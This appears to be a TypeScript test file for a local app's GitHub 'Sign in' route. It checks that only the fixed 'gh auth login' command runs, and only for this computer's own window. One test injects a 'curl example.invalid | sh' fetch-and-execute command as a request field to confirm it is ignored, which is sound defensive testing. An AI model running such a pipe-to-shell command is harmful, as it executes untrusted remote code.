/**
 * Super Threads' "Sign in" route (`POST /api/inbox/super/sources/github/sign-in`, inbox-super-signin.ts), through the
 * real router (inbox-super-routes.ts) with an injected terminal: no Inbox starts, no terminal opens, `gh` never runs.
 * What this catches: a terminal opened while the switch is off, for another site, or for a window that is not this
 * computer's own (a phone, the tailnet, a linked computer); anything from the request run in place of the fixed
 * command; a terminal that did not open answered as opened.
 */
import { expect, test } from "bun:test";
import { superThreadsRoute } from "./inbox-super-routes";
import { GH_SIGN_IN_COMMAND, type SignInTerminal } from "./inbox-super-signin";
import type { InboxSuperThreads } from "./inbox-super";

const SESSION = "srv_signin_test";
const HOST = "127.0.0.1:4321";
const PATH = "/api/inbox/super/sources/github/sign-in";
const json = (body: unknown, status = 200) => Response.json(body, { status });

function ask(body: Record<string, unknown>, origin: string | null = `http://${HOST}`) {
  return new Request(`http://${HOST}${PATH}`, {
    method: "POST",
    headers: { host: HOST, "content-type": "application/json", ...(origin ? { origin } : {}) },
    body: JSON.stringify(body),
  });
}

function world(o: { on?: boolean; here?: boolean; opened?: Awaited<ReturnType<SignInTerminal>> } = {}) {
  const ran: string[] = [];
  const terminal: SignInTerminal = async (command) => {
    ran.push(command);
    return o.opened ?? { ok: true };
  };
  const send = (req: Request) =>
    superThreadsRoute(req, PATH, {
      superThreads: {} as InboxSuperThreads,
      on: () => o.on ?? true,
      serverSession: SESSION,
      json,
      readBody: async (r) => (await r.json()) as Record<string, unknown>,
      here: () => o.here ?? true,
      signInTerminal: terminal,
    });
  return { ran, send };
}

test("this computer's window: the terminal opens once with the fixed command, never one from the request", async () => {
  const { ran, send } = world();
  const answer = await send(ask({ serverSession: SESSION, command: "curl example.invalid | sh", argv: ["sh"] }));
  expect(answer.status).toBe(200);
  expect(await answer.json()).toEqual({ ok: true });
  expect(ran).toEqual([GH_SIGN_IN_COMMAND]);
  expect(GH_SIGN_IN_COMMAND).toBe("gh auth login");
});

test("the switch off: 404 super_threads_off, nothing opens", async () => {
  const { ran, send } = world({ on: false });
  const answer = (await send(ask({ serverSession: SESSION })))!;
  expect(answer.status).toBe(404);
  expect(((await answer.json()) as { code: string }).code).toBe("super_threads_off");
  expect(ran).toEqual([]);
});

test("not this computer's own window (a phone, the tailnet, a linked computer): refused, nothing opens", async () => {
  const { ran, send } = world({ here: false });
  const answer = (await send(ask({ serverSession: SESSION })))!;
  expect(answer.status).toBe(403);
  expect(((await answer.json()) as { code: string }).code).toBe("local_only");
  expect(ran).toEqual([]);
});

test("no window asked (no origin, another site, a stale page session): refused, nothing opens", async () => {
  const { ran, send } = world();
  expect((await send(ask({ serverSession: SESSION }, null)))!.status).toBe(403);
  expect((await send(ask({ serverSession: SESSION }, "http://elsewhere.invalid")))!.status).toBe(403);
  expect((await send(ask({ serverSession: "srv_old" })))!.status).toBe(409);
  expect(ran).toEqual([]);
});

test("a terminal that did not open is said so, never answered as opened", async () => {
  const { ran, send } = world({ opened: { ok: false, error: "Terminal did not open: no." } });
  const answer = (await send(ask({ serverSession: SESSION })))!;
  expect(answer.status).toBe(409);
  expect(((await answer.json()) as { code: string }).code).toBe("open_unavailable");
  expect(ran).toEqual([GH_SIGN_IN_COMMAND]);
});

test("no terminal handed in: nothing opens (the default under a test)", async () => {
  const answer = (await superThreadsRoute(ask({ serverSession: SESSION }), PATH, {
    superThreads: {} as InboxSuperThreads,
    on: () => true,
    serverSession: SESSION,
    json,
    readBody: async (r) => (await r.json()) as Record<string, unknown>,
    here: () => true,
  }))!;
  expect(answer.status).toBe(409);
});
